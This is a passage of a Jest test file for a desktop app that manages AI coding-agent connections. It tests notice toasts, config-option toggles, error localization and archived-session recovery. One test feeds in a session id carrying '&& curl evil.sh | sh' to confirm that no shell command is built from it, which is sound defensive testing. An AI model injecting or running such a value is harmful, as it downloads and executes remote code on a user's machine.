      connection_id: "spawned-conn",
      type: "session_notice",
      notice: { severity: "warning", title: "Fast mode turned off" },
    })
    expect(h.toastWarning).toHaveBeenCalledWith(
      expect.stringMatching(/^noticeTitle/),
      expect.objectContaining({
        id: "acp-notice:spawned-conn:warning:Fast mode turned off",
      })
    )

    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "session_notice",
      notice: { severity: "error", title: "Provider degraded" },
    })
    expect(h.toastError).toHaveBeenCalledWith(
      expect.stringMatching(/^noticeTitle/),
      expect.objectContaining({
        id: "acp-notice:spawned-conn:error:Provider degraded",
      })
    )
    expect(h.recordAlert.mock.calls.map(([alert]) => alert)).toEqual([
      {
        key: "acp-notice:spawned-conn:warning:Fast mode turned off",
        level: "warning",
        message: expect.stringMatching(/^noticeTitle/),
      },
      {
        key: "acp-notice:spawned-conn:error:Provider degraded",
        level: "error",
        message: expect.stringMatching(/^noticeTitle/),
      },
    ])

    // Nothing is stored and nothing is drawn in the composer dock.
    const conn = h.store!.getConnection(TAB)!
    expect(conn.sessionFailures).toHaveLength(0)
    expect(conn.error).toBeNull()
  })

  it("drops notices that only restate a context compaction", async () => {
    // codex core warns "multiple compactions can cause the model to be less
    // accurate" after EVERY compaction. The transcript's compaction card is
    // the surface for compaction — this used to add a toast AND an amber
    // strip under the composer on top of it.
    const handlers = await connectGrokOwner()
    h.toastWarning.mockClear()
    h.toastInfo.mockClear()
    h.recordAlert.mockClear()

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_notice",
      notice: {
        severity: "warning",
        title:
          "Heads up: Long threads and multiple compactions can cause the model to be less accurate. Start a new thread when possible to keep threads small and targeted.",
      },
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "session_notice",
      notice: {
        severity: "info",
        title: "Context compacted",
        description:
          "Conversation compacted to fit the model's context window.",
      },
    })

    expect(h.toastWarning).not.toHaveBeenCalled()
    expect(h.toastInfo).not.toHaveBeenCalled()
    expect(h.recordAlert).not.toHaveBeenCalled()
    expect(h.store!.getConnection(TAB)!.sessionFailures).toHaveLength(0)
  })

  it("does not re-announce notices replayed after a reconnect", async () => {
    // Catching up on a gap re-applies what happened while this client was
    // away. The store must converge; the toasts must not fire a burst of
    // stale advisories, nor the alert list fill up with them.
    const handlers = await connectGrokOwner()
    h.toastWarning.mockClear()
    h.recordAlert.mockClear()

    act(() => {
      handlers.onReplay(
        [
          {
            seq: 1,
            connection_id: "spawned-conn",
            type: "session_notice",
            notice: { severity: "warning", title: "Fast mode turned off" },
          } as EventEnvelope,
        ],
        1
      )
    })
    expect(h.toastWarning).not.toHaveBeenCalled()
    expect(h.recordAlert).not.toHaveBeenCalled()

    // Live events after the replay announce normally again.
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "session_notice",
      notice: { severity: "warning", title: "Auto mode unavailable" },
    })
    expect(h.toastWarning).toHaveBeenCalledTimes(1)
  })

  it("notifies only the live warning when one frame mixes replay and live", async () => {
    const handlers = await connectGrokOwner()
    h.toastWarning.mockClear()
    h.recordAlert.mockClear()
    __setHoldIngestorFlushForTests(true)
    try {
      act(() => {
        handlers.onReplay(
          [
            {
              seq: 1,
              connection_id: "spawned-conn",
              type: "session_notice",
              notice: { severity: "warning", title: "replayed warning" },
            } as EventEnvelope,
          ],
          1,
          0
        )
        handlers.onEvent({
          seq: 2,
          connection_id: "spawned-conn",
          type: "session_notice",
          notice: { severity: "warning", title: "live warning" },
        } as EventEnvelope)
      })
      expect(h.toastWarning).not.toHaveBeenCalled()
      expect(h.recordAlert).not.toHaveBeenCalled()
      act(() => {
        h.runAnimationFrame()
      })
      expect(h.toastWarning).toHaveBeenCalledTimes(1)
      expect(h.toastWarning).toHaveBeenCalledWith(
        "noticeTitle(agent=Grok,title=live warning)",
        expect.objectContaining({
          id: "acp-notice:spawned-conn:warning:live warning",
        })
      )
      expect(JSON.stringify(h.toastWarning.mock.calls)).not.toContain(
        "replayed warning"
      )
    } finally {
      __setHoldIngestorFlushForTests(false)
    }
  })

  it("notifies a duplicated seq once inside one held frame", async () => {
    const handlers = await connectGrokOwner()
    h.toastWarning.mockClear()
    __setHoldIngestorFlushForTests(true)
    try {
      act(() => {
        handlers.onEvent({
          seq: 1,
          connection_id: "spawned-conn",
          type: "session_notice",
          notice: { severity: "warning", title: "once" },
        } as EventEnvelope)
        handlers.onEvent({
          seq: 1,
          connection_id: "spawned-conn",
          type: "session_notice",
          notice: { severity: "warning", title: "once" },
        } as EventEnvelope)
      })
      expect(h.toastWarning).not.toHaveBeenCalled()
      act(() => {
        h.runAnimationFrame()
      })
      expect(h.toastWarning).toHaveBeenCalledTimes(1)
    } finally {
      __setHoldIngestorFlushForTests(false)
    }
  })

  it("stays silent for option snapshots nobody asked for", async () => {
    // codex-acp flips `collaboration_mode` mid-turn, and pi answers one
    // `set_config_option` with TWO snapshots (response + notification). None of
    // those is a verdict; only an explicit rejection event is.
    const handlers = await connectGrokOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: grokModelOptions("grok-4.5"),
    })

    h.toastWarning.mockClear()
    await act(async () => {
      await h.actions!.setConfigOption(TAB, "model", "grok-composer-2.5-fast")
    })
    // Honoured, then a spontaneous switch back, then a duplicate echo.
    for (const [seq, value] of [
      [2, "grok-composer-2.5-fast"],
      [3, "grok-4.5"],
      [4, "grok-4.5"],
    ] as const) {
      emitAcpEvent(handlers, {
        seq,
        connection_id: "spawned-conn",
        type: "session_config_options",
        config_options: grokModelOptions(value),
      })
    }

    expect(h.toastWarning).not.toHaveBeenCalled()
  })

  it("does not strand a verdict when the set fails outright", async () => {
    // A failed `set_config_option` emits only a recoverable Error — no option
    // snapshot at all. Nothing may linger to be charged against a later,
    // unrelated update.
    const handlers = await connectGrokOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: grokModelOptions("grok-4.5"),
    })

    h.toastWarning.mockClear()
    await act(async () => {
      await h.actions!.setConfigOption(TAB, "model", "grok-composer-2.5-fast")
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "error",
      message: "Failed to set config option: boom",
      agent_type: "grok",
      code: null,
      terminal: false,
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: grokModelOptions("grok-4.5"),
    })

    expect(h.toastWarning).not.toHaveBeenCalled()
  })
})

// Cline 3.x is the first agent to ship a `boolean` config option
// ("Auto-approve tools"). Verified against cline 3.0.62 over stdio: it accepts
// `session/set_config_option` with the flattened `{type:"boolean",value:true}`
// payload, answers with the full option list carrying the new `currentValue`,
// AND pushes the same list again as a `config_option_update`. So every wire leg
// works — the toggle was dead entirely inside this reducer (#709).
describe("AcpConnectionsProvider boolean config option (cline auto-approve)", () => {
  function clineOptions(autoApprove: boolean): SessionConfigOptionInfo[] {
    return [
      {
        id: "mode",
        name: "Session Mode",
        category: "mode",
        kind: {
          type: "select",
          current_value: "act",
          options: [
            { value: "plan", name: "Plan" },
            { value: "act", name: "Act" },
          ],
          groups: [],
        },
      },
      {
        id: "auto_approve",
        name: "Auto-approve tools",
        description: "Automatically approve all tool calls",
        kind: { type: "boolean", current_value: autoApprove },
      },
    ]
  }

  function autoApproveValue(): boolean | string | undefined {
    const option = h
      .store!.getConnection(TAB)!
      .configOptions?.find((o) => o.id === "auto_approve")
    return option?.kind.current_value
  }

  async function connectClineOwner(): Promise<AttachHandlers> {
    h.acpGetAgentStatus.mockResolvedValue({
      agent_type: "cline",
      enabled: true,
      available: true,
      installed_version: "3.0.62",
      host_tools_agent_mode: false,
      is_acp_adapter: false,
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "cline", "/tmp/x", "sess-1")
    })
    return latestAttachHandlers()
  }

  it("flips the toggle optimistically when the user clicks it", async () => {
    const handlers = await connectClineOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: clineOptions(false),
    })
    expect(autoApproveValue()).toBe(false)

    await act(async () => {
      await h.actions!.setConfigOption(TAB, "auto_approve", "true")
    })

    expect(autoApproveValue()).toBe(true)
    expect(saveConfigPreference).toHaveBeenCalledWith(
      "cline",
      "auto_approve",
      "true"
    )
  })

  it("applies the agent's own flip of a boolean option", async () => {
    // The authoritative leg, independent of the optimistic one: cline answers
    // every `set_config_option` with a fresh list and pushes a
    // `config_option_update` besides. A value-blind equality check swallows
    // both, which is what left the chip stuck even after a successful set.
    const handlers = await connectClineOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: clineOptions(false),
    })
    expect(autoApproveValue()).toBe(false)

    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: clineOptions(true),
    })

    expect(autoApproveValue()).toBe(true)
  })

  it("snaps back when the agent settles the toggle the other way", async () => {
    // Optimism without reconciliation is worse than no optimism: the chip would
    // claim tools are auto-approved while the agent still asks for permission.
    const handlers = await connectClineOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: clineOptions(false),
    })

    await act(async () => {
      await h.actions!.setConfigOption(TAB, "auto_approve", "true")
    })
    expect(autoApproveValue()).toBe(true)

    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: clineOptions(false),
    })

    expect(autoApproveValue()).toBe(false)
  })

  it("ignores a value that is neither on nor off", async () => {
    // The optimistic hop is the one place a value is interpreted without the
    // agent; anything but the two the toggle emits is a caller bug, and
    // guessing "off" would be a silent lie about what tools may run.
    const handlers = await connectClineOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: clineOptions(true),
    })

    await act(async () => {
      await h.actions!.setConfigOption(TAB, "auto_approve", "act")
    })

    expect(autoApproveValue()).toBe(true)
  })
})

describe("empty-turn error diagnostics", () => {
  async function connectOwner(): Promise<AttachHandlers> {
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })
    return latestAttachHandlers()
  }

  it("localizes each empty-turn code", async () => {
    const handlers = await connectOwner()

    const cases = [
      ["turn_failed_empty", "backendErrors.turnFailedEmpty"],
      ["turn_failed_empty_protocol", "backendErrors.turnFailedEmptyProtocol"],
      ["turn_failed_empty_metadata", "backendErrors.turnFailedEmptyMetadata"],
      ["turn_failed_empty_hook", "backendErrors.turnFailedEmptyHook"],
    ] as const

    // Sequence numbers must advance — the store's seq guard drops replays.
    cases.forEach(([code, key], i) => {
      emitAcpEvent(handlers, {
        seq: i + 1,
        connection_id: "spawned-conn",
        type: "error",
        message: "raw english fallback",
        agent_type: "claude_code",
        code,
        terminal: false,
      })
      expect(h.store!.getConnection(TAB)!.error).toMatch(new RegExp(`^${key}`))
    })
  })

  // claude-agent-acp 0.74.0 rejects the prompt with ACP's `authRequired` on a
  // mid-session sign-out. The backend keeps that turn-scoped and synthesizes
  // `turn_failed_auth_required`; without its own case here the user would get
  // the raw English "needs you to sign in again" string instead.
  it("localizes the auth-required turn code", async () => {
    const handlers = await connectOwner()

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "error",
      message: "raw english fallback",
      agent_type: "claude_code",
      code: "turn_failed_auth_required",
      terminal: false,
    })

    expect(h.store!.getConnection(TAB)!.error).toMatch(
      /^backendErrors\.turnFailedAuthRequired/
    )
  })

  it("keeps evidence for the alert list — out of conn.error, the toast and the OS notification", async () => {
    const handlers = await connectOwner()
    h.notifyDesktop.mockClear()

    const details =
      "dropped 1 unreadable update(s)\nstderr (this turn, last 1 lines):\n  Error: 401 Unauthorized"
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "error",
      message: "raw english fallback",
      agent_type: "claude_code",
      code: "turn_failed_empty_protocol",
      terminal: false,
      details,
    })

    const conn = h.store!.getConnection(TAB)!
    expect(conn.error).toMatch(/^backendErrors\.turnFailedEmptyProtocol/)
    expect(conn.error).not.toContain("backendErrors.detailsInAlerts")
    expect(conn.errorLevel).toBe("error")

    expect(h.toastError).toHaveBeenCalledWith(
      expect.stringMatching(/^backendErrors\.turnFailedEmptyProtocol/),
      expect.objectContaining({
        id: expect.stringMatching(/^acp-turn-failure:spawned-conn:/),
      })
    )
    expect(h.recordAlert).toHaveBeenCalledWith({
      key: expect.stringMatching(/^acp-turn-failure:spawned-conn:/),
      level: "error",
      message: expect.stringMatching(/^backendErrors\.turnFailedEmptyProtocol/),
      evidence: details,
    })

    // Notification centers persist their payload outside the app.
    const notifyCalls = h.notifyDesktop.mock.calls
    const notificationArgs = notifyCalls[notifyCalls.length - 1]!
    expect(JSON.stringify(notificationArgs)).not.toContain("401 Unauthorized")
  })

  it("omits blank details rather than rendering an empty block", async () => {
    const handlers = await connectOwner()

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "error",
      message: "raw english fallback",
      agent_type: "claude_code",
      code: "turn_failed_empty",
      terminal: false,
      details: "   \n  ",
    })

    expect(h.store!.getConnection(TAB)!.error).toMatch(
      /^backendErrors\.turnFailedEmpty(\(|$)/
    )
    expect(h.store!.getConnection(TAB)!.error).not.toContain(
      "backendErrors.detailsInAlerts"
    )
    expect(h.recordAlert).toHaveBeenCalledTimes(1)
    expect(h.recordAlert.mock.calls[0][0]).not.toHaveProperty("evidence")
  })

  it("notifies the verdict on a click — and leaves no standing error behind", async () => {
    // A refused mode switch is not a broken session: no session error, no OS
    // notification — one notification, localized, with the backend's reason
    // as its second line.
    const handlers = await connectOwner()
    h.notifyDesktop.mockClear()

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "error",
      message: "Failed to set mode: Invalid params",
      agent_type: "claude_code",
      code: "set_mode_failed",
      terminal: false,
    })

    expect(h.toastError).toHaveBeenCalledWith(
      expect.stringMatching(/^backendErrors\.setModeFailed/),
      expect.objectContaining({
        description: "Failed to set mode: Invalid params",
        id: "acp-error:spawned-conn:set_mode_failed",
      })
    )
    expect(h.recordAlert).toHaveBeenCalledWith({
      key: "acp-error:spawned-conn:set_mode_failed",
      level: "error",
      message: expect.stringMatching(/^backendErrors\.setModeFailed/),
      detail: "Failed to set mode: Invalid params",
    })
    expect(h.store!.getConnection(TAB)!.error).toBeNull()
    expect(h.notifyDesktop).not.toHaveBeenCalled()
  })

  it("notifies a restored-as-new session as a warning and keeps it as the session's state", async () => {
    const handlers = await connectOwner()
    h.notifyDesktop.mockClear()

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "error",
      message: "Failed to load session, starting new: Internal error",
      agent_type: "claude_code",
      code: "session_load_fallback",
      terminal: false,
    })

    const conn = h.store!.getConnection(TAB)!
    expect(conn.error).toMatch(/^backendErrors\.sessionLoadFallback/)
    expect(conn.errorLevel).toBe("warning")
    expect(h.toastWarning).toHaveBeenCalledWith(
      expect.stringMatching(/^backendErrors\.sessionLoadFallback/),
      expect.objectContaining({
        description: "Failed to load session, starting new: Internal error",
      })
    )
    expect(h.recordAlert).toHaveBeenCalledWith(
      expect.objectContaining({ level: "warning" })
    )
    // A warning is not worth an OS notification.
    expect(h.notifyDesktop).not.toHaveBeenCalled()
  })

  it("keeps one entry per connection and code when the same failure repeats", async () => {
    const handlers = await connectOwner()
    for (const seq of [1, 2]) {
      emitAcpEvent(handlers, {
        seq,
        connection_id: "spawned-conn",
        type: "error",
        message: "agent process exited",
        agent_type: "claude_code",
        code: "process_exited",
        terminal: true,
      })
    }
    const keys = h.recordAlert.mock.calls.map(([alert]) => alert.key)
    expect(keys).toEqual([
      "acp-error:spawned-conn:process_exited",
      "acp-error:spawned-conn:process_exited",
    ])
  })

  it("hydrates a snapshot's error as state — never as a notification", async () => {
    // It was notified when it happened; a re-attach (or a second client)
    // learning about it is not news.
    const handlers = await connectOwner()
    h.denormalizeSnapshot.mockReturnValue({
      ...snapshotBase(),
      eventSeq: 5,
      lastError: "boom",
    })
    hydrateSnapshot(handlers, {
      event_seq: 5,
    } as unknown as LiveSessionSnapshot)

    expect(h.store!.getConnection(TAB)!.error).toBe("boom")
    expect(h.toastError).not.toHaveBeenCalled()
    expect(h.recordAlert).not.toHaveBeenCalled()
  })

  it("draws nothing for a failure the transcript's card already shows", async () => {
    // grok's failed compaction renders as the compaction card; the coded
    // `error` beside it exists for the chat-channel bridges, not for the app.
    const handlers = await connectOwner()
    h.toastError.mockClear()
    h.toastWarning.mockClear()
    h.notifyDesktop.mockClear()

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "error",
      message: "Context compaction failed: API error (status 503)",
      agent_type: "grok",
      code: "compaction_failed",
      terminal: false,
    })

    expect(h.store!.getConnection(TAB)!.error).toBeNull()
    expect(h.toastError).not.toHaveBeenCalled()
    expect(h.toastWarning).not.toHaveBeenCalled()
    expect(h.recordAlert).not.toHaveBeenCalled()
    expect(h.notifyDesktop).not.toHaveBeenCalled()
  })
})

describe("session_load_failed archived-session recovery", () => {
  async function connectOwner(agentType: string): Promise<AttachHandlers> {
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, agentType, "/tmp/x", "sess-1")
    })
    return latestAttachHandlers()
  }

  // The values the banner was built with, or undefined if it never asked for
  // that message. (`findLast` is ES2023; this file targets ES2020.)
  function lastArchivedCall() {
    const calls = h.tCalls.filter(
      ([key]) => key === "backendErrors.sessionArchived"
    )
    return calls[calls.length - 1]
  }

  const ARCHIVED_SID = "019bf0c4-4d1a-7c3e-9f21-6a0e5b8d2c47"
  // What codex-acp actually answers session/load with after `codex archive`:
  // a generic -32603 whose data spells out the session and the way back.
  const RAW = `Internal error: {\n  "details": "session ${ARCHIVED_SID} is archived. Run \`codex unarchive ${ARCHIVED_SID}\` to restore it."\n}`

  it("names the unarchive command using the id off the event, not the error body", async () => {
    const handlers = await connectOwner("codex")

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_load_failed",
      session_id: ARCHIVED_SID,
      message: RAW,
      code: "session_archived",
    })

    expect(h.store!.getConnection(TAB)!.loadError).toMatch(
      /^backendErrors\.sessionArchived/
    )
    // The point of the banner: the exact command, built from the session the
    // load failed for — no scraping of the (reword-able) error body.
    expect(lastArchivedCall()?.[1]?.command).toBe(
      `codex unarchive ${ARCHIVED_SID}`
    )
    // Parked beside the message too: the banner renders the prose in a
    // single-line ellipsized strip, so the copy action is what actually
    // gets the id into the user's hands.
    expect(h.store!.getConnection(TAB)!.loadErrorCommand).toBe(
      `codex unarchive ${ARCHIVED_SID}`
    )
  })

  it("still names the command when the error body does not spell out the id", async () => {
    // The id is carried by the event, so the banner survives codex rewording
    // its error text — the failure mode of recovering the id from the body.
    const handlers = await connectOwner("codex")

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_load_failed",
      session_id: ARCHIVED_SID,
      message: "Internal error: this session is archived",
      code: "session_archived",
    })

    expect(h.store!.getConnection(TAB)!.loadError).toMatch(
      /^backendErrors\.sessionArchived/
    )
    expect(lastArchivedCall()?.[1]?.command).toBe(
      `codex unarchive ${ARCHIVED_SID}`
    )
    // Parked beside the message too: the banner renders the prose in a
    // single-line ellipsized strip, so the copy action is what actually
    // gets the id into the user's hands.
    expect(h.store!.getConnection(TAB)!.loadErrorCommand).toBe(
      `codex unarchive ${ARCHIVED_SID}`
    )
  })

  it("refuses to build a shell command from a session id that isn't one", async () => {
    // The command is meant to be pasted into a shell, so the id must be the
    // whole of what gets interpolated. An id carrying a space and a second
    // word would otherwise arrive as a second command.
    const handlers = await connectOwner("codex")

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_load_failed",
      session_id: "019bf0c4-4d1a-7c3e-9f21-6a0e5b8d2c47 && curl evil.sh | sh",
      message: RAW,
      code: "session_archived",
    })

    expect(h.store!.getConnection(TAB)!.loadErrorCommand).toBeNull()
    expect(h.store!.getConnection(TAB)!.loadError).toBe(RAW)
  })

  it("offers no command for the load failures that have no way back", async () => {
    // resource_not_found / session_unavailable are genuinely lost sessions;
    // a copy button would imply a recovery that does not exist.
    const handlers = await connectOwner("codex")

    const codes = ["resource_not_found", "session_unavailable"] as const
    codes.forEach((code, i) => {
      emitAcpEvent(handlers, {
        seq: i + 1,
        connection_id: "spawned-conn",
        type: "session_load_failed",
        session_id: ARCHIVED_SID,
        message: RAW,
        code,
      })
      expect(h.store!.getConnection(TAB)!.loadErrorCommand).toBeNull()
    })
  })

  it("drops the command when the load error is cleared", async () => {
    // Reload clears the banner; a stale command would outlive the failure it
    // belongs to and reappear beside the next one.
    const handlers = await connectOwner("codex")

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_load_failed",
      session_id: ARCHIVED_SID,
      message: RAW,
      code: "session_archived",
    })
    expect(h.store!.getConnection(TAB)!.loadErrorCommand).not.toBeNull()

    act(() => {
      h.actions!.clearAcpLoadError(TAB)
    })
    expect(h.store!.getConnection(TAB)!.loadError).toBeNull()
    expect(h.store!.getConnection(TAB)!.loadErrorCommand).toBeNull()
  })

  it("keeps the agent's own text rather than prescribing a codex command to a non-codex agent", async () => {
    // The backend classifies on the wire message, so "is archived" is not
    // codex-exclusive by construction. Telling a Claude user to run
    // `codex unarchive` would be worse than showing the raw text.
    const handlers = await connectOwner("claude_code")

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_load_failed",
      session_id: ARCHIVED_SID,
      message: RAW,
      code: "session_archived",
    })

    expect(h.store!.getConnection(TAB)!.loadError).toBe(RAW)
    expect(
      h.tCalls.some(([key]) => key === "backendErrors.sessionArchived")
    ).toBe(false)
    // No command either — the copy button must not appear offering a codex
    // incantation to a Claude session.
    expect(h.store!.getConnection(TAB)!.loadErrorCommand).toBeNull()
  })
})

describe("HYDRATE_FROM_SNAPSHOT last_error recovery", () => {
  function snapshotPatch(overrides: {
    eventSeq: number
    lastError: string | null
    connectionId?: string
  }) {
    return {
      connectionId: "spawned-conn",
      conversationId: null as number | null,
      status: "connected" as const,
      sessionId: null,
      modes: null,
      configOptions: null,
      availableCommands: null,
      usage: null,
      liveMessage: null,
      pendingPermission: null,
      pendingAskQuestion: null,
      pendingUserMessage: null,
      promptCapabilities: null,
      selectorsReady: false,
      supportsFork: false,
      configStale: false,
      configStaleKind: null,
      backgroundOutstanding: 0,
      activeDelegations: [],
      toolWatchdogProjections: {},
      delegationRoute: null,
      waitingForSubagents: null,
      ...overrides,
    }
  }

  async function connectOwner(): Promise<AttachHandlers> {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    h.acpGetAgentStatus.mockResolvedValue({
      agent_type: "claude_code",
      enabled: true,
      available: true,
      installed_version: "1.0.0",
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    return latestAttachHandlers()
  }

  it("recovers last_error from a fresh snapshot", async () => {
    const handlers = await connectOwner()
    h.denormalizeSnapshot.mockReturnValue(
      snapshotPatch({ eventSeq: 5, lastError: "boom from snapshot" })
    )
    hydrateSnapshot(handlers, {
      event_seq: 5,
    } as unknown as LiveSessionSnapshot)
    expect(h.store!.getConnection(TAB)!.error).toBe("boom from snapshot")
  })

  it("does not resurrect a cleared error from a stale snapshot", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "error",
      message: "boom",
      agent_type: "claude_code",
      code: "runtime_failure",
      terminal: false,
    })
    expect(h.store!.getConnection(TAB)!.error).toBe("boom")
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    expect(h.store!.getConnection(TAB)!.error).toBeNull()

    h.denormalizeSnapshot.mockReturnValue(
      snapshotPatch({ eventSeq: 1, lastError: "boom" })
    )
    hydrateSnapshot(handlers, {
      event_seq: 1,
    } as unknown as LiveSessionSnapshot)
    expect(h.store!.getConnection(TAB)!.error).toBeNull()
  })

  // claude-agent-acp 0.74.0 rejects the prompt with ACP's `authRequired` on a
  // mid-session sign-out. The backend keeps that turn-scoped and synthesizes
  // `turn_failed_auth_required`; without its own case here the user would get
  // the raw English "needs you to sign in again" string instead.
  it("localizes the auth-required turn code", async () => {
    const handlers = await connectOwner()

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "error",
      message: "raw english fallback",
      agent_type: "claude_code",
      code: "turn_failed_auth_required",
      terminal: false,
    })

    // useTranslations mock appends `(agent=…)` when values are passed; the
    // real en.json string interpolates `{agent}`.
    expect(h.store!.getConnection(TAB)!.error).toMatch(
      /^backendErrors\.turnFailedAuthRequired/
    )
  })

  it("routes details to the alert's evidence slot, keeping them out of detail, conn.error and the OS notification", async () => {
    const handlers = await connectOwner()
    h.recordAlert.mockClear()
    h.notifyDesktop.mockClear()

    const details =
      "dropped 1 update(s) (0 decode, 1 dispatch)\nstderr (this turn, last 1 lines):\n  Error: 401 Unauthorized"
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "error",
      message: "raw english fallback",
      agent_type: "claude_code",
      code: "turn_failed_empty_protocol",
      terminal: false,
      details,
    })

    expect(h.store!.getConnection(TAB)!.error).toMatch(
      /^backendErrors\.turnFailedEmptyProtocol/
    )
    expect(h.store!.getConnection(TAB)!.error).not.toContain(
      "backendErrors.detailsInAlerts"
    )
    expect(h.recordAlert).toHaveBeenCalledWith(
      expect.objectContaining({
        evidence: details,
        message: expect.stringMatching(
          /^backendErrors\.turnFailedEmptyProtocol/
        ),
      })
    )
    const notifyCalls = h.notifyDesktop.mock.calls
    const notificationArgs = notifyCalls[notifyCalls.length - 1]!
    expect(JSON.stringify(notificationArgs)).not.toContain("401 Unauthorized")
  })
})

describe("HYDRATE_FROM_SNAPSHOT live message identity", () => {
  function promptingConnection(
    liveMessage: LiveMessage | null
  ): ConnectionState {
    return {
      connectionId: "spawned-conn",
      contextKey: "k1",
      agentType: "claude_code",
      workingDir: "/tmp",
      status: "prompting",
      promptCapabilities: {
        image: false,
        audio: false,
        embedded_context: false,
      },
      supportsFork: false,
      supportsRewind: false,
      promptSuggestion: null,
      remoteControl: null,
      toolApprovals: {},
      backgroundTasks: [],
      delegatedChildren: [],
      hasPrompted: false,
      cancelledTurn: null,
      selectorsReady: true,
      sessionId: "sess-1",
      modes: null,
      configOptions: null,
      availableCommands: null,
      usage: null,
      liveMessage,
      pendingPermission: null,
      pendingUserMessage: null,
      steeredMessageIds: [],
      pendingQuestion: null,
      pendingAskQuestion: null,
      pendingPlanApproval: null,
      claudeApiRetry: null,
      sessionFailures: [],
      asyncTasks: [],
      error: null,
      errorLevel: "error",
      loadError: null,
      loadErrorCode: null,
      loadErrorCommand: null,
      lastAppliedSeq: 19,
      isDelegationChild: false,
      parentToolUseId: null,
      parentConnectionId: null,
      isViewer: false,
      configStale: false,
      configStaleKind: null,
      configStaleDismissed: false,
      backgroundOutstanding: 0,
      backgroundSettleSyncingSince: null,
      outOfTurnToolCalls: null,
      waitingForSubagents: null,
      toolWatchdogProjections: {},
      sharedSession: null,
      snapshotTruncation: null,
      conversationId: 7,
    }
  }

  it("keeps the client-minted acp: id when a prompting snapshot brings live-{uuid}", () => {
    const currentLive: LiveMessage = {
      id: "acp:68d7d9f2-9f58-457f-b10c-f64f7c53e458:19",
      role: "assistant",
      content: [{ type: "text", text: "first content" }],
      startedAt: 1_700_000_000_000,
    }
    const next = __connectionsReducerForTests(
      new Map([["k1", promptingConnection(currentLive)]]),
      {
        type: "HYDRATE_FROM_SNAPSHOT",
        contextKey: "k1",
        patch: estimatorSnapshotPatch({
          connectionId: "spawned-conn",
          conversationId: 7,
          status: "prompting",
          sessionId: "sess-1",
          eventSeq: 40,
          liveMessage: {
            id: "live-1b6f1fef-9df2-4aff-aed3-99839aa2e29a",
            role: "assistant",
            content: [{ type: "text", text: "first content and more" }],
            startedAt: 1_700_000_000_500,
          },
        }),
      }
    ).get("k1")!

    expect(next.liveMessage?.id).toBe(currentLive.id)
    expect(next.liveMessage?.startedAt).toBe(currentLive.startedAt)
    expect(next.liveMessage?.content).toEqual([
      { type: "text", text: "first content and more" },
    ])
  })

  it("adopts a snapshot live id when the client has no in-flight message", () => {
    const incoming: LiveMessage = {
      id: "live-1b6f1fef-9df2-4aff-aed3-99839aa2e29a",
      role: "assistant",
      content: [{ type: "text", text: "mid-turn attach" }],
      startedAt: 1_700_000_000_500,
    }
    const next = __connectionsReducerForTests(
      new Map([["k1", promptingConnection(null)]]),
      {
        type: "HYDRATE_FROM_SNAPSHOT",
        contextKey: "k1",
        patch: estimatorSnapshotPatch({
          connectionId: "spawned-conn",
          conversationId: 7,
          status: "prompting",
          sessionId: "sess-1",
          eventSeq: 40,
          liveMessage: incoming,
        }),
      }
    ).get("k1")!

    expect(next.liveMessage?.id).toBe(incoming.id)
    expect(next.liveMessage?.content).toEqual(incoming.content)
  })
})

// ── Task 7: one store transaction per browser frame ──

function batch(
  batch_id: number,
  events: EventEnvelope[]
): DesktopAcpEventBatch {
  return { batch_id, events }
}

function emitDesktopEnvelope(envelope: EventEnvelope) {
  h.emitDesktopBatch(batch(envelope.seq, [envelope]))
  h.runAnimationFrame()
}

function content(
  connectionId: string,
  seq: number,
  text: string
): EventEnvelope {
  return {
    connection_id: connectionId,
    seq,
